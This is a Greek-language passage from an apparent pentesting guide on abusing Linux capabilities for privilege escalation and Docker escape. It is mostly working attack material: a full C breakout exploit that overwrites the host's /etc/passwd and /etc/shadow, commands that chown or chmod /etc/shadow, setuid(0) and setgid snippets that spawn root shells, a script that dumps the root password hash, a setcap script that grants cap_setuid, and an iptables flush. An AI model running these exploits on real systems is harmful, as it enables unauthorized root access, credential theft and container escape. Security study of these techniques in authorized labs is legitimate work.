Η `CAP_DAC_READ_SEARCH` επιτρέπει την κλήση `open_by_handle_at(2)`, αλλά **δεν** παρακάμπτει τους ελέγχους δικαιωμάτων εγγραφής. Η εγγραφή μέσω ενός επιλυμένου handle απαιτεί επιπλέον δικαιώματα εγγραφής για το αποτελεσματικό UID/GID συστήματος αρχείων της διεργασίας ή μέσω ACL, ή την `CAP_DAC_OVERRIDE`. Επιπλέον, η αναφορά στο σύστημα αρχείων του κεντρικού υπολογιστή, οι υποστηριζόμενοι χειριστές αρχείων, το προσαρτημένο σύστημα αρχείων με δυνατότητα εγγραφής και οι πολιτικές του runtime/LSM πρέπει να επιτρέπουν την ενέργεια. Ελέγξτε τις ενεργές δυνατότητες και την ταυτότητα· καμία δυνατότητα από μόνη της δεν αποδεικνύει ότι ο στόχος του κεντρικού υπολογιστή είναι εγγράψιμος. Δείτε τα [capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html) και [open_by_handle_at(2)](https://man7.org/linux/man-pages/man2/open_by_handle_at.2.html).<sup>[[14]](#references)[[26]](#references)</sup>

Πρώτα απ’ όλα, διαβάστε την προηγούμενη ενότητα που αφορά την [**κατάχρηση της δυνατότητας DAC_READ_SEARCH για την ανάγνωση αυθαίρετων αρχείων**](linux-capabilities.md#cap_dac_read_search) του κεντρικού υπολογιστή και **μεταγλωττίστε** το exploit.\
Το ακόλουθο ιστορικό παράδειγμα επιχειρεί να ανοίξει ένα επιλυμένο αρχείο με `O_RDWR`· επιτυγχάνει μόνο όταν πληρούνται οι προϋποθέσεις του προηγούμενου συστήματος αρχείων και των δικαιωμάτων εγγραφής:

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker_write.c -o shocker_write
// ./shocker_write /etc/passwd passwd

struct my_file_handle {
  unsigned int handle_bytes;
  int handle_type;
  unsigned char f_handle[8];
};
void die(const char * msg) {
  perror(msg);
  exit(errno);
}
void dump_handle(const struct my_file_handle * h) {
  fprintf(stderr, "[*] #=%d, %d, char nh[] = {", h -> handle_bytes,
    h -> handle_type);
  for (int i = 0; i < h -> handle_bytes; ++i) {
    fprintf(stderr, "0x%02x", h -> f_handle[i]);
    if ((i + 1) % 20 == 0)
      fprintf(stderr, "\n");
    if (i < h -> handle_bytes - 1)
      fprintf(stderr, ", ");
  }
  fprintf(stderr, "};\n");
}
int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle *oh)
{
  int fd;
  uint32_t ino = 0;
  struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
  };
  DIR * dir = NULL;
  struct dirent * de = NULL;
  path = strchr(path, '/');
  // recursion stops if path has been resolved
  if (!path) {
    memcpy(oh -> f_handle, ih -> f_handle, sizeof(oh -> f_handle));
    oh -> handle_type = 1;
    oh -> handle_bytes = 8;
    return 1;
  }
  ++path;
  fprintf(stderr, "[*] Resolving '%s'\n", path);
  if ((fd = open_by_handle_at(bfd, (struct file_handle * ) ih, O_RDONLY)) < 0)
    die("[-] open_by_handle_at");
  if ((dir = fdopendir(fd)) == NULL)
    die("[-] fdopendir");
  for (;;) {
    de = readdir(dir);
    if (!de)
      break;
    fprintf(stderr, "[*] Found %s\n", de -> d_name);
    if (strncmp(de -> d_name, path, strlen(de -> d_name)) == 0) {
      fprintf(stderr, "[+] Match: %s ino=%d\n", de -> d_name, (int) de -> d_ino);
      ino = de -> d_ino;
      break;
    }
  }
  fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
  if (de) {
    for (uint32_t i = 0; i < 0xffffffff; ++i) {
      outh.handle_bytes = 8;
      outh.handle_type = 1;
      memcpy(outh.f_handle, & ino, sizeof(ino));
      memcpy(outh.f_handle + 4, & i, sizeof(i));
      if ((i % (1 << 20)) == 0)
        fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de -> d_name, i);
      if (open_by_handle_at(bfd, (struct file_handle * ) & outh, 0) > 0) {
        closedir(dir);
        close(fd);
        dump_handle( & outh);
        return find_handle(bfd, path, & outh, oh);
      }
    }
  }
  closedir(dir);
  close(fd);
  return 0;
}
int main(int argc, char * argv[]) {
  char buf[0x1000];
  int fd1, fd2;
  struct my_file_handle h;
  struct my_file_handle root_h = {
    .handle_bytes = 8,
    .handle_type = 1,
    .f_handle = {
      0x02,
      0,
      0,
      0,
      0,
      0,
      0,
      0
    }
  };
  fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");
  read(0, buf, 1);
  // get a FS reference from something mounted in from outside
  if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
    die("[-] open");
  if (find_handle(fd1, argv[1], & root_h, & h) <= 0)
    die("[-] Cannot find valid handle!");
  fprintf(stderr, "[!] Got a final handle!\n");
  dump_handle( & h);
  if ((fd2 = open_by_handle_at(fd1, (struct file_handle * ) & h, O_RDWR)) < 0)
    die("[-] open_by_handle");
  char * line = NULL;
  size_t len = 0;
  FILE * fptr;
  ssize_t read;
  fptr = fopen(argv[2], "r");
  while ((read = getline( & line, & len, fptr)) != -1) {
    write(fd2, line, read);
  }
  printf("Success!!\n");
  close(fd2);
  close(fd1);
  return 0;
}
```

Για να ξεφύγετε από το κοντέινερ Docker, θα μπορούσατε να **κατεβάσετε** τα αρχεία `/etc/shadow` και `/etc/passwd` από τον κεντρικό υπολογιστή, να **προσθέσετε** σε αυτά έναν **νέο χρήστη**, και να χρησιμοποιήσετε το **`shocker_write`** για να τα αντικαταστήσετε. Στη συνέχεια, να **συνδεθείτε** μέσω **ssh**.

**Ο κώδικας αυτής της τεχνικής αντιγράφηκε από το εργαστήριο «Κατάχρηση της δυνατότητας DAC_OVERRIDE» από** [**https://www.pentesteracademy.com**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

## CAP_CHOWN

**Αυτή η δυνατότητα επιτρέπει σε μια διεργασία να αλλάζει την ιδιοκτησία αρχείων**.<sup>[[14]](#references)</sup>

**Παράδειγμα με δυαδικό αρχείο**

Ας υποθέσουμε ότι το δυαδικό αρχείο **`python`** έχει αυτή τη δυνατότητα· μπορείτε να αλλάξετε τον ιδιοκτήτη ενός αρχείου, όπως του **`shadow`**, και στη συνέχεια να αξιοποιήσετε την πρόσβαση που αποκτήσατε για να το τροποποιήσετε, εφόσον το επιτρέπουν τα υπόλοιπα δικαιώματα:

```bash
python -c 'import os;os.chown("/etc/shadow",1000,1000)'
```

Ή, με το δυαδικό αρχείο **`ruby`** να διαθέτει αυτή τη δυνατότητα:

```bash
ruby -e 'require "fileutils"; FileUtils.chown(1000, 1000, "/etc/shadow")'
```

## CAP_FOWNER

**Αυτή η δυνατότητα παρακάμπτει τους ελέγχους ιδιοκτησίας για πολλές λειτουργίες αρχείων, συμπεριλαμβανομένης της αλλαγής δικαιωμάτων**.<sup>[[14]](#references)</sup>

**Παράδειγμα με δυαδικό αρχείο**

Αν η Python έχει αυτή τη δυνατότητα, μπορείτε να τροποποιήσετε τα δικαιώματα του αρχείου shadow, να **αλλάξετε τον κωδικό πρόσβασης του root** και να κλιμακώσετε τα προνόμιά σας:

```bash
python -c 'import os; os.chmod("/etc/shadow", 0o666)'
```

### CAP_SETUID

**Αυτή η δυνατότητα επιτρέπει σε μια διεργασία να αλλάξει το ενεργό αναγνωριστικό χρήστη, με την επιφύλαξη των κανόνων διαπιστευτηρίων και δυνατοτήτων που επιβάλλει ο πυρήνας**.<sup>[[14]](#references)</sup>

**Παράδειγμα με δυαδικό αρχείο**

Αν η Python έχει αυτή τη **δυνατότητα**, μπορείτε να την καταχραστείτε πολύ εύκολα για να κλιμακώσετε τα προνόμιά σας σε root:

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

**Ένας άλλος τρόπος:**

```python
import os
import prctl
#add the capability to the effective set
prctl.cap_effective.setuid = True
os.setuid(0)
os.system("/bin/bash")
```

Για ένα **προσαρμοσμένο** εκτελέσιμο με ενεργό `CAP_SETUID`, εξετάστε τη διαδρομή εκτέλεσης κώδικα στην οποία είναι δυνατή η πρόσβαση, αντί να υποθέτετε ότι η δυνατότητα από μόνη της παρέχει κέλυφος. Το κείμενο που ελέγχει ο καλών και περνά ως *συμβολοσειρά μορφοποίησης* στο [`printf`](https://man7.org/linux/man-pages/man3/printf.3.html) μπορεί να αποκαλύψει ή να αλλοιώσει τη μνήμη της διεργασίας· μια χρήσιμη μετάβαση προνομίων εξακολουθεί να εξαρτάται από μια ευάλωτη κλήση, ελεγχόμενη είσοδο και μια επόμενη ενέργεια μετά το `setuid(0)`. Αν αυτή η ενέργεια εκκινεί ένα εξωτερικό βοηθητικό πρόγραμμα με το όνομά του, επαληθεύστε την ενεργή ταυτότητα κατά την εκκίνησή του, το πραγματικό `PATH` και αν ένας κατάλογος που αναζητείται νωρίτερα είναι εγγράψιμος και προσπελάσιμος από τον καλούντα. Ένα μη ενεργό χαρακτηριστικό αρχείου, το `no_new_privs`, μια σταθερή διαδρομή προς αξιόπιστο βοηθητικό πρόγραμμα ή ένας κλάδος κώδικα στον οποίο δεν είναι δυνατή η πρόσβαση αλλάζουν το αποτέλεσμα. Εξετάστε το δυαδικό αρχείο ή τον διαθέσιμο πηγαίο κώδικα εκτός σύνδεσης· μην εκτελείτε ύποπτα προνομιούχα βοηθητικά προγράμματα κατά τη συνήθη απαρίθμηση.

## CAP_SETGID

**Αυτή η δυνατότητα επιτρέπει σε μια διεργασία να αλλάξει το ενεργό αναγνωριστικό ομάδας, με την επιφύλαξη των κανόνων διαπιστευτηρίων και δυνατοτήτων που επιβάλλει ο πυρήνας**.<sup>[[14]](#references)</sup>

Υπάρχουν πολλά αρχεία που μπορείτε να **αντικαταστήσετε για να κλιμακώσετε τα προνόμιά σας,** [**μπορείτε να βρείτε ιδέες εδώ**](../processes-crontab-systemd-dbus/payloads-to-execute.md#overwriting-a-file-to-escalate-privileges).

**Παράδειγμα με δυαδικό αρχείο**

Σε αυτή την περίπτωση, αναζητήστε ενδιαφέροντα αρχεία που είναι αναγνώσιμα από μια ομάδα, επειδή μπορείτε να προσποιηθείτε ότι ανήκετε σε οποιαδήποτε ομάδα:

```bash
#Find every file writable by a group
find / -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file writable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file readable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=r -exec ls -lLd {} \; 2>/dev/null
```

Μόλις βρείτε ένα αρχείο που μπορείτε να εκμεταλλευτείτε (διαβάζοντάς το ή γράφοντάς το) για να κλιμακώσετε τα προνόμιά σας, μπορείτε να **ανοίξετε ένα κέλυφος προσποιούμενοι ότι ανήκετε στην ενδιαφέρουσα ομάδα** με:

```python
import os
os.setgid(42)
os.system("/bin/bash")
```

Σε αυτή την περίπτωση, προσποιηθήκατε ότι ανήκετε στην ομάδα shadow, ώστε να μπορείτε να διαβάσετε το αρχείο `/etc/shadow`:

```bash
cat /etc/shadow
```

### <span class="translation-source-anchor" id="combined-chain-cap_setgid--cap_chown"></span>Συνδυαστική αλυσίδα: CAP_SETGID + CAP_CHOWN

Όταν και οι δύο δυνατότητες είναι διαθέσιμες στο ίδιο βοηθητικό πρόγραμμα, μια πρακτική αλυσίδα ενεργειών είναι η εξής:

1. Αλλάξτε το EGID σε `shadow` (ή σε κάποια άλλη προνομιούχα ομάδα).
2. Χρησιμοποιήστε το `chown` στο `/etc/shadow` για να ορίσετε το UID σας, διατηρώντας την ομάδα `shadow`.
3. Διαβάστε ένα hash-στόχο και κάντε αποκρυπτογράφηση ή pivot.

```python
import os

# Replace values with real IDs from `id` / `getent group shadow`
LAB_UID = 1000
SHADOW_GID = 42

os.setgid(SHADOW_GID)
os.chown("/etc/shadow", LAB_UID, SHADOW_GID)
os.system("grep '^root:' /etc/shadow > /tmp/root.hash")
```

Έτσι αποφεύγετε την ανάγκη να αποκτήσετε απευθείας πλήρη πρόσβαση root, κάτι που συνήθως αρκεί για να κινηθείτε πλευρικά αξιοποιώντας επαναχρησιμοποιημένα διαπιστευτήρια.

Αν είναι εγκατεστημένο το **docker** , μπορείτε να **προσποιηθείτε** ότι ανήκετε στην **ομάδα docker** και να την εκμεταλλευτείτε για να επικοινωνήσετε με το [**socket του docker** και να κλιμακώσετε τα προνόμιά σας](#writable-docker-socket).

## CAP_SETFCAP

**Αυτή η δυνατότητα επιτρέπει σε μια διεργασία να ορίζει δυνατότητες αρχείων**.<sup>[[14]](#references)</sup>

**Παράδειγμα με δυαδικό αρχείο**

Αν η python έχει αυτή τη **δυνατότητα**, μπορείτε να την εκμεταλλευτείτε πολύ εύκολα για να κλιμακώσετε τα προνόμιά σας σε root:

```python:setcapability.py
import ctypes, sys

#Load needed library
#You can find which library you need to load checking the libraries of local setcap binary
# ldd /sbin/setcap
libcap = ctypes.cdll.LoadLibrary("libcap.so.2")

libcap.cap_from_text.argtypes = [ctypes.c_char_p]
libcap.cap_from_text.restype = ctypes.c_void_p
libcap.cap_set_file.argtypes = [ctypes.c_char_p,ctypes.c_void_p]

#Give setuid cap to the binary
cap = 'cap_setuid+ep'
path = sys.argv[1]
print(path)
cap_t = libcap.cap_from_text(cap)
status = libcap.cap_set_file(path,cap_t)

if(status == 0):
    print (cap + " was successfully added to " + path)
```

```bash
python setcapability.py /usr/bin/python2.7
```

> [!WARNING]
> Ένα σύνολο δυνατοτήτων που ορίζεται σε ένα νέο αρχείο αντικαθιστά το προηγούμενο σύνολο· αν στη συνέχεια εκτελεστεί το βοηθητικό πρόγραμμα μόνο με τις νέες δυνατότητες, ενδέχεται να μην διατηρεί πλέον το `CAP_SETFCAP` για να ενημερώσει κάποιο άλλο αρχείο.<sup>[[14]](#references)[[25]](#references)</sup>

Μόλις αποκτήσετε τη [δυνατότητα SETUID](linux-capabilities.md#cap_setuid), μπορείτε να μεταβείτε στην αντίστοιχη ενότητα για να δείτε πώς να κλιμακώσετε τα προνόμιά σας.

**Παράδειγμα με περιβάλλον (διαφυγή από το Docker)**

Το προεπιλεγμένο σύνολο δυνατοτήτων που τεκμηριώνει το Docker περιλαμβάνει το **CAP_SETFCAP**, αλλά το πραγματικό σύνολο εξαρτάται από τη διαμόρφωση του περιβάλλοντος εκτέλεσης.<sup>[[19]](#references)</sup>
Μπορείτε να ελέγξετε τις δυνατότητες της διεργασίας με:

```bash
cat /proc/`pidof bash`/status | grep Cap
CapInh: 00000000a80425fb
CapPrm: 00000000a80425fb
CapEff: 00000000a80425fb
CapBnd: 00000000a80425fb
CapAmb: 0000000000000000

capsh --decode=00000000a80425fb
0x00000000a80425fb=cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
```

Αυτή η δυνατότητα επιτρέπει την εγγραφή δυνατοτήτων σε αρχεία, αλλά από μόνη της δεν παραχωρεί αυτές τις δυνατότητες στην τρέχουσα διεργασία ούτε παρακάμπτει τους κανόνες για το αρχείο, το σύνολο περιορισμού δυνατοτήτων και τους χώρους ονομάτων που εφαρμόζονται κατά την εκτέλεση του αρχείου.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/gdb
/usr/bin/gdb = cap_sys_ptrace,cap_sys_admin+eip

setcap cap_sys_admin,cap_sys_ptrace+eip /usr/bin/gdb

/usr/bin/gdb
bash: /usr/bin/gdb: Operation not permitted
```

Οι επιτρεπόμενες δυνατότητες του αρχείου περιορίζονται από το σύνολο περιορισμού δυνατοτήτων της διεργασίας, ενώ το ενεργό bit του αρχείου καθορίζει αν το επιτρεπόμενο σύνολο του αρχείου προστίθεται στο ενεργό σύνολο της διεργασίας. Γι' αυτό η προσθήκη δυνατοτήτων σε ένα αρχείο δεν σημαίνει ότι κάθε ζητούμενη δυνατότητα θα είναι αυτόματα διαθέσιμη κατά την εκτέλεσή του.<sup>[[14]](#references)</sup>

## CAP_SYS_RAWIO

Η [**CAP_SYS_RAWIO**](https://man7.org/linux/man-pages/man7/capabilities.7.html) παρέχει πολλές ευαίσθητες λειτουργίες, όπως πρόσβαση στα `/dev/mem`, `/dev/kmem` ή `/proc/kcore`, τροποποίηση του `mmap_min_addr`, πρόσβαση στις κλήσεις συστήματος `ioperm(2)` και `iopl(2)`, καθώς και διάφορες εντολές δίσκου. Το `FIBMAP ioctl(2)` είναι επίσης ενεργοποιημένο μέσω αυτής της δυνατότητας, κάτι που έχει προκαλέσει προβλήματα στο [παρελθόν](http://lkml.iu.edu/hypermail/linux/kernel/9907.0/0132.html). Σύμφωνα με τη σελίδα εγχειριδίου, αυτό επιτρέπει επίσης στον κάτοχο να εκτελεί διάφορες λειτουργίες ειδικές για συσκευές σε άλλες συσκευές.<sup>[[14]](#references)</sup>

Αυτό μπορεί να είναι χρήσιμο για **κλιμάκωση προνομίων** και **διαφυγή από το Docker**.<sup>[[14]](#references)</sup>

Η δυνατότητα από μόνη της δεν εκθέτει χρήσιμη διεπαφή. Για να διαφύγει κάποιος από ένα κοντέινερ απαιτείται επιπλέον προσβάσιμη συσκευή ή πηγή του κεντρικού συστήματος, δικαιώματα στο device-cgroup και στο σύστημα αρχείων, καθώς και τεχνική ειδική για το υλικό και τον πυρήνα. Οι αυστηροί περιορισμοί στο `/dev/mem`, το κλείδωμα του πυρήνα, η εικονικοποίηση, το seccomp και οι πολιτικές LSM συνήθως αποκλείουν τις γενικές διαδρομές. Επαληθεύστε πρώτα τη δυνατότητα και την έκθεσή της:

```bash
capsh --print | grep cap_sys_rawio
ls -l /dev/mem /dev/port 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

Αν το `/dev/mem` είναι η εγκεκριμένη διεπαφή, ένα προσωρινό εργαστήριο μπορεί να επιδείξει διαρροή μνήμης κόμβου πέρα από τα όρια διαβάζοντας και κατακερματίζοντας μια περιοχή που έχει επιλεγεί από τον χάρτη υλικού του εργαστηρίου:

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

Μην μαντεύετε την περιοχή: η ανάγνωση ορισμένων περιοχών MMIO μπορεί να έχει παρενέργειες, ενώ μια έγκυρη διεύθυνση σε μία πλατφόρμα μπορεί να ελέγχει υλικό ή μνήμη πυρήνα σε άλλη. Η τροποποίηση μνήμης πυρήνα ή ο έλεγχος συσκευής απαιτεί εγκεκριμένη, ειδική για την πλατφόρμα απόδειξη· δεν υπάρχει ασφαλές, καθολικό παράδειγμα απευθείας εγγραφής.

## CAP_KILL

**Αυτή η δυνατότητα παρακάμπτει τους ελέγχους δικαιωμάτων για την αποστολή σημάτων σε διεργασίες, στις περιπτώσεις που ορίζει ο πυρήνας**.<sup>[[14]](#references)</sup>

**Παράδειγμα με δυαδικό αρχείο**

Ας υποθέσουμε ότι το δυαδικό αρχείο **`python`** έχει αυτήν τη δυνατότητα. Αν μπορούσατε **επίσης να τροποποιήσετε κάποια ρύθμιση υπηρεσίας ή υποδοχής** (ή οποιοδήποτε αρχείο ρυθμίσεων σχετικό με μια υπηρεσία), θα μπορούσατε να τοποθετήσετε μια κερκόπορτα σε αυτό, και έπειτα να τερματίσετε τη διεργασία που σχετίζεται με αυτήν την υπηρεσία και να περιμένετε να εκτελεστεί το νέο αρχείο ρυθμίσεων με την κερκόπορτά σας.

```python
#Use this python code to kill arbitrary processes
import os
import signal
pgid = os.getpgid(341)
os.killpg(pgid, signal.SIGKILL)
```

**Κλιμάκωση προνομίων με kill**

Αν έχετε τη δυνατότητα kill και εκτελείται ένα **πρόγραμμα Node ως root** (ή ως διαφορετικός χρήστης), πιθανότατα θα μπορούσατε να του **στείλετε** το **σήμα SIGUSR1** και να το κάνετε να **ανοίξει τον αποσφαλματωτή Node** , στον οποίο θα μπορούσατε να συνδεθείτε.

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```


{{#ref}}
../software-information/electron-cef-chromium-debugger-abuse.md
{{#endref}}


## CAP_NET_BIND_SERVICE

**Αυτή η δυνατότητα επιτρέπει τη σύνδεση σε θύρες Διαδικτύου κάτω από την 1024.** Δεν παρέχει άμεσα ευρύτερη κλιμάκωση προνομίων.<sup>[[14]](#references)</sup>

**Παράδειγμα με δυαδικό αρχείο**

Αν το **`python`** έχει αυτήν τη δυνατότητα, θα μπορεί να ακούει σε οποιαδήποτε θύρα και ακόμη και να συνδέεται από αυτήν σε οποιαδήποτε άλλη θύρα (ορισμένες υπηρεσίες απαιτούν οι συνδέσεις να προέρχονται από θύρες με συγκεκριμένα προνόμια).

{{#tabs}}
{{#tab name="Listen"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0', 80))
s.listen(1)
conn, addr = s.accept()
while True:
        output = connection.recv(1024).strip();
        print(output)
```

{{#endtab}}

{{#tab name="Connect"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0',500))
s.connect(('10.10.10.10',500))
```

{{#endtab}}
{{#endtabs}}

## CAP_NET_RAW

Το [**CAP_NET_RAW**](https://man7.org/linux/man-pages/man7/capabilities.7.html) επιτρέπει στις διεργασίες να **δημιουργούν RAW και PACKET sockets**, ώστε να μπορούν να παράγουν και να στέλνουν αυθαίρετα πακέτα δικτύου. Αυτό μπορεί να οδηγήσει σε κινδύνους ασφαλείας σε περιβάλλοντα με κοντέινερ, όπως πλαστογράφηση πακέτων, εισαγωγή κίνησης και παράκαμψη των ελέγχων πρόσβασης στο δίκτυο. Κακόβουλοι χρήστες θα μπορούσαν να το εκμεταλλευτούν για να παρέμβουν στη δρομολόγηση των κοντέινερ ή να θέσουν σε κίνδυνο την ασφάλεια του δικτύου του κεντρικού συστήματος, ιδίως χωρίς επαρκή προστασία από τείχος προστασίας. Επιπλέον, το **CAP_NET_RAW** υποστηρίζει λειτουργίες όπως το ping μέσω αιτημάτων RAW ICMP.<sup>[[14]](#references)</sup>

**Αυτό μπορεί να επιτρέψει την καταγραφή πακέτων με κατάλληλη διεπαφή socket.** Δεν παρέχει άμεσα ευρύτερη κλιμάκωση προνομίων.<sup>[[14]](#references)</sup>

Για μια διαδρομή έκθεσης διαπιστευτηρίων, επιβεβαιώστε επίσης ότι ο τρέχων λογαριασμός μπορεί να εκτελέσει ένα εργαλείο καταγραφής με ενεργές δυνατότητες, ότι η σχετική κίνηση διέρχεται από διεπαφή ορατή στον χώρο ονομάτων δικτύου του και ότι τα δεδομένα ελέγχου ταυτότητας αποστέλλονται ως απλό κείμενο. Για παράδειγμα, διαπιστευτήρια HTTP Basic μέσω μη κρυπτογραφημένου HTTP μπορούν να παρατηρηθούν στη διεπαφή loopback, αν το εργαλείο καταγραφής έχει πρόσβαση σε αυτήν. Η μετάβαση σε άλλον λογαριασμό απαιτεί επιπλέον τα διαπιστευτήρια που καταγράφηκαν να είναι έγκυρα για διαφορετική ταυτότητα· μια δυνατότητα αρχείου ή ένα ορατό αίτημα σύνδεσης από μόνα τους δεν αποδεικνύουν επαναχρησιμοποίηση κωδικού πρόσβασης.

Σε έναν ασύρματο κεντρικό υπολογιστή, ένα εκτελέσιμο εργαλείο ελέγχου WPS, όπως το `reaver`, με ενεργό `CAP_NET_RAW`, καθώς και ένα AP και μια διεπαφή σε λειτουργία monitor ορατά μέσω του `iw dev`, αποτελούν ένα ακόμη στοιχείο για έλεγχο. Αυτό **δεν** αποδεικνύει ότι είναι δυνατή η αξιοποίηση για κλιμάκωση προνομίων: το AP πρέπει να επιτρέπει έλεγχο ταυτότητας WPS PIN χωρίς αποτελεσματικό κλείδωμα, να είναι προσβάσιμο από την ασύρματη διεπαφή και να αποκαλύπτει ένα PSK· τα προνόμια του κεντρικού υπολογιστή αλλάζουν μόνο αν αυτό το PSK χρησιμοποιείται ξανά για κάποιον λογαριασμό. Η παθητική απαρίθμηση πρέπει να αναφέρει τις λειτουργίες και τις δυνατότητες των διεπαφών, όχι να εκπέμπει διερευνητικά πακέτα ή να δοκιμάζει PIN. Ανατρέξτε στο [CERT/CC VU#723755](https://www.kb.cert.org/vuls/id/723755) για την αδυναμία του WPS PIN και στην [τεκμηρίωση του έργου Reaver](https://github.com/shift/reaver-wps) για τη συμπεριφορά του εργαλείου.

**Παράδειγμα με δυαδικό αρχείο**

Αν το δυαδικό αρχείο **`tcpdump`** έχει αυτήν τη δυνατότητα, θα μπορείτε να το χρησιμοποιήσετε για να καταγράψετε πληροφορίες δικτύου.

```bash
getcap -r / 2>/dev/null
/usr/sbin/tcpdump = cap_net_raw+ep
```

Αν το **περιβάλλον** παρέχει αυτήν τη δυνατότητα, το **`tcpdump`** μπορεί επίσης να τη χρησιμοποιήσει για την παρακολούθηση της κίνησης.<sup>[[14]](#references)</sup>

**Παράδειγμα με δυαδικό αρχείο 2**

Το ακόλουθο παράδειγμα είναι κώδικας **`python2`** , ο οποίος μπορεί να φανεί χρήσιμος για την υποκλοπή της κίνησης της διεπαφής «**lo**» (**localhost**). Ο κώδικας προέρχεται από το εργαστήριο «_Τα βασικά: CAP-NET_BIND + NET_RAW_» από το [https://attackdefense.pentesteracademy.com/](https://attackdefense.pentesteracademy.com).<sup>[[1]](#references)</sup>

```python
import socket
import struct

flags=["NS","CWR","ECE","URG","ACK","PSH","RST","SYN","FIN"]

def getFlag(flag_value):
    flag=""
    for i in xrange(8,-1,-1):
        if( flag_value & 1 <<i ):
            flag= flag + flags[8-i] + ","
    return flag[:-1]

s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 2**30)
s.bind(("lo",0x0003))

flag=""
count=0
while True:
    frame=s.recv(4096)
    ip_header=struct.unpack("!BBHHHBBH4s4s",frame[14:34])
    proto=ip_header[6]
    ip_header_size = (ip_header[0] & 0b1111) * 4
    if(proto==6):
        protocol="TCP"
        tcp_header_packed = frame[ 14 + ip_header_size : 34 + ip_header_size]
        tcp_header = struct.unpack("!HHLLHHHH", tcp_header_packed)
        dst_port=tcp_header[0]
        src_port=tcp_header[1]
        flag=" FLAGS: "+getFlag(tcp_header[4])

    elif(proto==17):
        protocol="UDP"
        udp_header_packed_ports = frame[ 14 + ip_header_size : 18 + ip_header_size]
        udp_header_ports=struct.unpack("!HH",udp_header_packed_ports)
        dst_port=udp_header[0]
        src_port=udp_header[1]

    if (proto == 17 or proto == 6):
        print("Packet: " + str(count) + " Protocol: " + protocol + " Destination Port: " + str(dst_port) + " Source Port: " + str(src_port) + flag)
        count=count+1
```

## CAP_NET_ADMIN + CAP_NET_RAW

Το [**CAP_NET_ADMIN**](https://man7.org/linux/man-pages/man7/capabilities.7.html) παρέχει στον κάτοχό του τη δυνατότητα να **τροποποιεί τις ρυθμίσεις δικτύου**, συμπεριλαμβανομένων των ρυθμίσεων τείχους προστασίας, των πινάκων δρομολόγησης, των δικαιωμάτων υποδοχών και των ρυθμίσεων διεπαφών δικτύου στον τρέχοντα χώρο ονομάτων δικτύου. Μπορεί επίσης να ενεργοποιήσει τη λειτουργία promiscuous σε μια διεπαφή αυτού του χώρου ονομάτων· έτσι ενδέχεται να εκτεθεί η κίνηση που παραδίδεται στη διεπαφή, αλλά αυτό από μόνο του δεν επιτρέπει την παρακολούθηση αυθαίρετων διεπαφών σε άλλους χώρους ονομάτων δικτύου.<sup>[[14]](#references)</sup>

Αυτές οι λειτουργίες επηρεάζουν τον **τρέχοντα χώρο ονομάτων δικτύου** της διεργασίας. Ο έλεγχος της κατάστασης δικτύου του κεντρικού υπολογιστή απαιτεί `--network=host`, `hostNetwork: true` στο Kubernetes ή έναν ξεχωριστό μηχανισμό εισόδου σε χώρο ονομάτων. Το `CAP_NET_RAW` από μόνο του δεν παρέχει γενική πρόσβαση σε κέλυφος του κεντρικού υπολογιστή, αλλά έχει συμμετάσχει σε μια τεκμηριωμένη, ειδική για συγκεκριμένο πρωτόκολλο διαδρομή διαφυγής: μια ιστορική αλυσίδα GCE συνδύαζε root, τον χώρο ονομάτων δικτύου του κεντρικού υπολογιστή, `CAP_NET_ADMIN`, `CAP_NET_RAW`, κίνηση μεταδεδομένων σε απλό κείμενο και ένα αίτημα προς τον guest agent, ευάλωτο σε συνθήκες ανταγωνισμού, για εισαγωγή κλειδιού SSH. Ανατρέξτε στο [GCP - Διαφυγή από Docker μέσω δικτύου](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html) για όλες τις προϋποθέσεις και τις επιφυλάξεις σχετικά με τα σύγχρονα μεταδεδομένα μέσω HTTPS.

**Παράδειγμα με δυαδικό αρχείο**

Ας υποθέσουμε ότι το **δυαδικό αρχείο python** έχει αυτές τις δυνατότητες.

```python
#Dump iptables filter table rules
import iptc
import pprint
json=iptc.easy.dump_table('filter',ipv6=False)
pprint.pprint(json)

#Flush iptables filter table
import iptc
iptc.easy.flush_table('filter')
```

## CAP_LINUX_IMMUTABLE

